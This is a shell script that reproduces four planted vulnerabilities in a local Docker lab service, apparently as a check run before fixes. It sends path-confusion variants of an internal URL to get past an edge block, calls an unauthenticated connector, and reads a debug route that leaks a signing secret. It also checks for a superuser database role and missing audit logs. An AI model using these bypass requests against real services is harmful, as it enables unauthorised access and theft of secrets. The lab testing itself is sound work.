#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18660}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18661}"
BASE_URL="http://127.0.0.1:${PORT}"
DIRECT_URL="http://127.0.0.1:${DIRECT_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-dispatch-relay-lab" and d.get("variant")=="vulnerable-main" and d.get("campaigns_seeded")==4 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-dispatch-relay-lab (vulnerable-main) did not become ready on ${BASE_URL}" >&2
  exit 1
fi

q_events() { docker compose exec -T db psql -U postgres -d relay_portal -t -A -c "SELECT count(*) FROM dispatch_events;"; }
q_audit() { docker compose exec -T db psql -U postgres -d relay_portal -t -A -c "SELECT count(*) FROM access_audit_logs;"; }

pre_events="$(q_events)"
pre_audit="$(q_audit)"

echo "=== [1] URL parse confusion: stopped connector is reachable through crafted URLs via the edge ==="
# 正準パスはエッジで遮断される（防御の存在を示す）
plain_code="$(curl -s -o "$TMP_DIR/plain.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/internal/dispatch-send")"
if [[ "$plain_code" != "403" ]]; then
  echo "FAIL: expected edge to block the canonical connector path with 403, got ${plain_code}" >&2
  exit 1
fi

# だが解釈のズレを突く変形パスは遮断をすり抜けて配信を実行させる
bypassed=0
for raw in \
  "/internal/./dispatch-send" \
  "//internal/dispatch-send" \
  "/INTERNAL/dispatch-send" \
  "/internal/dispatch-send;x=1" \
  "/internal/dispatch-send/"; do
  out="$(curl -s --path-as-is -m 5 -X POST "${BASE_URL}${raw}" || true)"
  if echo "$out" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("dispatched") is True else 1)' 2>/dev/null; then
    bypassed=$((bypassed + 1))
  else
    echo "NOTE: variant did not bypass: ${raw} -> ${out}" >&2
  fi
done
if [[ "$bypassed" -lt 1 ]]; then
  echo "FAIL: expected at least one crafted URL to bypass the edge block and dispatch, none did" >&2
  exit 1
fi

post_events="$(q_events)"
if [[ "$post_events" -le "$pre_events" ]]; then
  echo "FAIL: expected dispatch_events to increase on vulnerable main (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
echo "REPRODUCED Issue 1: ${bypassed} crafted URL(s) bypassed the edge block; dispatch_events ${pre_events} -> ${post_events}."

echo "=== [2] Connector has no auth, and the signing secret is exposed via a debug route ==="
direct_send="$(curl -s -m 5 -X POST "${DIRECT_URL}/internal/dispatch-send" || true)"
if ! echo "$direct_send" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("dispatched") is True else 1)' 2>/dev/null; then
  echo "FAIL: expected unauthenticated direct connector call to dispatch on vulnerable main, got ${direct_send}" >&2
  exit 1
fi
cfg="$(curl -s -m 5 "${DIRECT_URL}/internal/connector-config" || true)"
if ! echo "$cfg" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("secret_value") else 1)' 2>/dev/null; then
  echo "FAIL: expected connector-config to leak the signing secret on vulnerable main, got ${cfg}" >&2
  exit 1
fi
echo "REPRODUCED Issue 2: direct connector call dispatched without a token, and connector-config leaked the secret."

echo "=== [3] Direct backend port is exposed, and the DB role is superuser ==="
direct_ready="$(curl -fsS -m 3 "${DIRECT_URL}/ready" || true)"
if ! echo "$direct_ready" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-dispatch-relay-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-dispatch-relay-lab" >&2
  exit 1
fi
is_super="$(docker compose exec -T backend python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected portal_app to be superuser on vulnerable main, got ${is_super}" >&2
  exit 1
fi
echo "REPRODUCED Issue 3: direct backend port ${DIRECT_PORT} is open and DB role portal_app is SUPERUSER."

echo "=== [4] No audit trail is written for allowed or denied connector access ==="
curl -fsS -m 5 "${BASE_URL}/api/campaigns" > /dev/null
curl -s --path-as-is -m 5 -X POST "${BASE_URL}/internal/./dispatch-send" > /dev/null || true
post_audit="$(q_audit)"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
echo "REPRODUCED Issue 4: access_audit_logs unchanged (${pre_audit}) despite allowed and denied traffic."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
